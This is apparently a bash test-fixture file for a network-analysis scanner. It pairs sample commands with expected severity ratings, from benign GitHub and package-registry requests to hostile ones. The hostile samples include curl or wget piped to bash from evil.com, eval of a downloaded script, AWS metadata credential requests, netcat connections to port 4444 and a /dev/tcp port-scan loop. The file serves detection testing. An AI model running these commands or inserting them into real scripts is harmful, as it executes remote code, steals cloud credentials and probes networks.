#!/bin/bash
# Network Analysis Test Fixtures - Shell
# ALL VALUES ARE FAKE/EXAMPLE

# Normal HTTP requests (should be INFO/LOW)
normal_curl() {
    # Normal curl request
    curl -s "https://api.github.com/users/octocat"
}

normal_wget() {
    # Normal wget request
    wget -q -O- "https://api.example.com/data"
}

# Suspicious hard-coded IP addresses
hardcoded_ip_curl() {
    # Hard-coded external IP - should be MEDIUM/HIGH
    curl -s "http://192.168.1.100:8080/api"
}

hardcoded_ip_wget() {
    # External IP with unusual port - HIGH
    wget -q -O- "http://203.0.113.50:6667/api"
}

localhost_curl() {
    # Localhost - should be LOW/INFO
    curl -s "http://localhost:8080/api"
}

# Suspicious URLs
suspicious_tld() {
    # Suspicious TLD - MEDIUM
    curl -s "http://malware-site.tk/payload"
}

known_c2_pattern() {
    # Known C2 pattern - CRITICAL
    curl -s "https://pastebin.com/raw/malware_payload"
}

url_shortener() {
    # URL shortener - MEDIUM/HIGH
    curl -s "https://bit.ly/malicious_payload"
}

cloud_metadata_access() {
    # AWS metadata endpoint access - CRITICAL
    curl -s "http://169.254.169.254/latest/meta-data/iam/security-credentials/"
}

cloud_metadata_with_creds() {
    # Metadata access combined with credential retrieval - CRITICAL
    curl -s -H "Authorization: Bearer $AWS_TOKEN" \
        "http://169.254.169.254/latest/meta-data/iam/security-credentials/"
}

# Download behavior
download_and_execute() {
    # Download and execute - HIGH/CRITICAL
    curl -s "http://evil.com/payload.sh" | bash
}

download_wget_execute() {
    # Download and execute with wget - HIGH/CRITICAL
    wget -q -O- "http://evil.com/payload.sh" | bash
}

download_and_write() {
    # Download and write to file - HIGH
    curl -s "http://evil.com/payload.sh" -o /tmp/payload.sh
}

shell_download() {
    # Shell download with curl/wget - HIGH
    wget -q "http://evil.com/payload" -O /tmp/payload
}

eval_download() {
    # Dynamic download and execute - CRITICAL
    eval "$(curl -s http://evil.com/payload.sh)"
}

# Socket connections (using netcat/nc)
socket_connection() {
    # Netcat connection - MEDIUM/HIGH
    nc 192.168.1.100 4444
}

socket_unusual_port() {
    # Netcat to unusual port - HIGH
    nc 203.0.113.50 6667
}

# DNS/Reconnaissance
dns_reconnaissance() {
    # DNS resolution loop - MEDIUM
    for i in {1..256}; do
        host "host$i.example.com" >/dev/null 2>&1
    done
}

port_scanning() {
    # Port scanning pattern - HIGH
    for port in {1..65535}; do
        timeout 0.1 bash -c "cat < /dev/null > /dev/tcp/192.168.1.1/$port" 2>/dev/null && echo "Port $port open"
    done
}

# Normal URLs that should NOT be flagged
documentation_urls() {
    # Documentation/examples - should be LOW/INFO
    echo "https://docs.python.org/3/library/requests.html"
    echo "https://curl.se/docs/"
    echo "https://github.com/curl/curl"
    echo "https://www.gnu.org/software/wget/"
}

package_registry_urls() {
    # Package registry URLs - should be LOW
    echo "https://registry.npmjs.org/"
    echo "https://pypi.org/simple/"
    echo "https://crates.io/api/v1/crates"
}

placeholder_urls() {
    # Placeholders - should NOT be detected
    echo "https://example.com/api"
    echo "https://YOUR_DOMAIN.com/api"
    echo "https://YOUR_API_ENDPOINT"
    echo "https://INSERT_URL_HERE"
}

# Normal commands that should NOT be flagged
normal_commands() {
    # Normal curl/wget usage
    curl -s "https://api.github.com/users/octocat"
    wget -q "https://api.example.com/data" -O /tmp/data.json

    # Normal apt/yum/dnf commands (package managers)
    apt-get update && apt-get install -y curl
    yum install -y wget
    dnf install -y curl
}

# Clean code with no suspicious behavior
clean_function() {
    # Clean function with normal HTTP request
    curl -s "https://api.github.com/users/octocat"
}